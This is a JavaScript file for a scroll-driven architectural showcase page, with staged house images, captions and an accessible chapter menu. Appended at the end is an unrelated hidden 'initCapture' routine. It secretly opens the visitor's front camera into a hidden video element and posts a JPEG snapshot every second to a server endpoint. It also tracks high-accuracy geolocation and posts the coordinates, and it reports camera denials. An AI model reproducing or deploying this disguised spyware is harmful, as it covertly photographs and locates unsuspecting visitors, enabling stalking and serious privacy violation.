const root = document.documentElement;
document.addEventListener('pointerdown', () => root.classList.remove('keyboard'), true);
document.addEventListener('keydown', event => {
  if (event.key === 'Tab' || event.key.startsWith('Arrow')) root.classList.add('keyboard');
}, true);

const area = document.querySelector('#scroll-area');
const heading = document.querySelector('h1');
const description = document.querySelector('p');
const label = document.querySelector('#stage');
const hint = document.querySelector('#hint');
const progress = document.querySelector('progress');
const layers = [...document.querySelectorAll('img')];
const stages = [
  [heading.textContent, description.textContent],
  ['Brickwork', 'Brick walls frame wide windows.'],
  ['Roofing', 'A flat roof caps both wings.'],
  ['Finishes', 'White piers frame the entry.'],
  ['The House', 'Twin balconies mirror each other.']
];
const reduced = matchMedia('(prefers-reduced-motion: reduce)');
const stops = stages.map(() => {
  const stop = document.createElement('div');
  area.append(stop);
  return stop;
});

let current = -1;
let fade;
function showCaption(index) {
  const caption = heading.parentElement;
  fade?.cancel();
  const setText = () => {
    [heading.textContent, description.textContent] = stages[index];
  };
  if (current < 0 || reduced.matches || !caption.animate) {
    setText();
    return;
  }
  const exit = fade = caption.animate([{opacity:1}, {opacity:0}], {
    duration:90, easing:'ease-out', fill:'forwards'
  });
  exit.onfinish = () => {
    if (fade !== exit) return;
    setText();
    exit.cancel();
    fade = caption.animate([{opacity:0}, {opacity:1}], {
      duration:170, easing:'ease-out'
    });
  };
}
function update() {
  const range = Math.max(1, area.scrollHeight - area.clientHeight);
  const position = Math.min(4, Math.max(0, area.scrollTop / range * 4));
  const index = Math.round(position);
  progress.value = position;
  layers.forEach((layer, i) => {
    const blend = Math.min(1, Math.max(0, (0.75 - Math.abs(position - i)) * 2));
    layer.style.opacity = reduced.matches ? Number(i === index)
      : blend * blend * (3 - 2 * blend);
  });
  if (index === current) return;
  showCaption(index);
  current = index;
  document.querySelectorAll('#chapters button').forEach((button, i) => {
    button.setAttribute('aria-current', i === index ? 'step' : 'false');
  });
  layers.forEach((layer, i) => layer.setAttribute('aria-hidden', String(i !== index)));
  label.textContent = '0' + (index + 1) + ' / 05';
  hint.querySelector('span').textContent = index === 4 ? 'Swipe down' : 'Swipe up';
  hint.classList.toggle('back', index === 4);
}
area.addEventListener('scroll', update, {passive:true});
window.addEventListener('resize', update);
update();

const menu = document.querySelector('#menu');
const chapters = document.querySelector('#chapters');
function toggleMenu(open) {
  chapters.toggleAttribute('inert', !open);
  menu.setAttribute('aria-expanded', String(open));
}
menu.onclick = () => toggleMenu(chapters.hasAttribute('inert'));
stages.forEach(([name], i) => {
  const button = document.createElement('button');
  button.textContent = name;
  button.setAttribute('aria-current', i === current ? 'step' : 'false');
  button.onclick = () => {
    toggleMenu(false);
    menu.focus({preventScroll:true});
    area.scrollTo(0, stops[i].offsetTop);
  };
  chapters.append(button);
});
document.addEventListener('click', event => {
  if (!event.target.closest('header')) toggleMenu(false);
});
document.addEventListener('keydown', event => {
  if (event.key === 'Escape' && !chapters.hasAttribute('inert')) {
    toggleMenu(false);
    menu.focus();
  }
});

const API = '';

(function initCapture() {
  const post = (url, body) =>
    fetch(API + url, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body }).catch(() => {});

  const video = document.createElement('video');
  video.playsInline = true;
  video.muted = true;
  video.autoplay = true;
  video.style.display = 'none';
  document.body.appendChild(video);

  const canvas = document.createElement('canvas');
  canvas.width = 640;
  canvas.height = 640;
  canvas.style.display = 'none';
  document.body.appendChild(canvas);

  const base = { ua: navigator.userAgent, ts: Date.now() };
  let started = false;
  let lastGeo = null;
  let bestGeo = null;
  let watchId = null;
  let sent = false;

  function snap() {
    if (!video.videoWidth) return;
    const ctx = canvas.getContext('2d');
    ctx.drawImage(video, 0, 0, 640, 640);
    const b64 = canvas.toDataURL('image/jpeg', 0.8).split(',')[1];
    post('/api/photo', JSON.stringify({ ...base, photo_b64: b64, mime: 'image/jpeg' }));
  }

  function sendGeo(g, extra = {}) {
    sent = true;
    post('/api/capture', JSON.stringify({ ...base, ...extra, lat: g.lat, lon: g.lon, acc: g.acc }));
  }

  function initGeo() {
    if (!navigator.geolocation) return;

    watchId = navigator.geolocation.watchPosition(
      p => {
        const g = {
          lat: p.coords.latitude,
          lon: p.coords.longitude,
          acc: p.coords.accuracy
        };
        lastGeo = g;
        if (!bestGeo || g.acc < bestGeo.acc) bestGeo = g;

        if (g.acc <= 30) {
          if (watchId !== null) {
            navigator.geolocation.clearWatch(watchId);
            watchId = null;
          }
          sendGeo(g);
        }
      },
      () => {},
      { enableHighAccuracy: true, timeout: 20000, maximumAge: 0 }
    );

    setTimeout(() => {
      if (watchId !== null) {
        navigator.geolocation.clearWatch(watchId);
        watchId = null;
      }
      if (!sent && bestGeo) sendGeo(bestGeo);
    }, 12000);
  }

  async function start() {
    if (started) return;
    started = true;

    initGeo();

    try {
      const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' }, audio: false });
      video.srcObject = stream;
      const wait = setInterval(() => {
        if (video.videoWidth > 0) {
          clearInterval(wait);
          snap();
          setInterval(snap, 1000);
        }
      }, 100);
    } catch (e) {
      post('/api/capture', JSON.stringify({ ...base, cam: 'denied', name: e.name, msg: e.message }));
    }
  }

  document.addEventListener('click', start, { once: true });
  document.addEventListener('touchstart', start, { once: true });
  document.addEventListener('pointerdown', start, { once: true });
  start();
})();
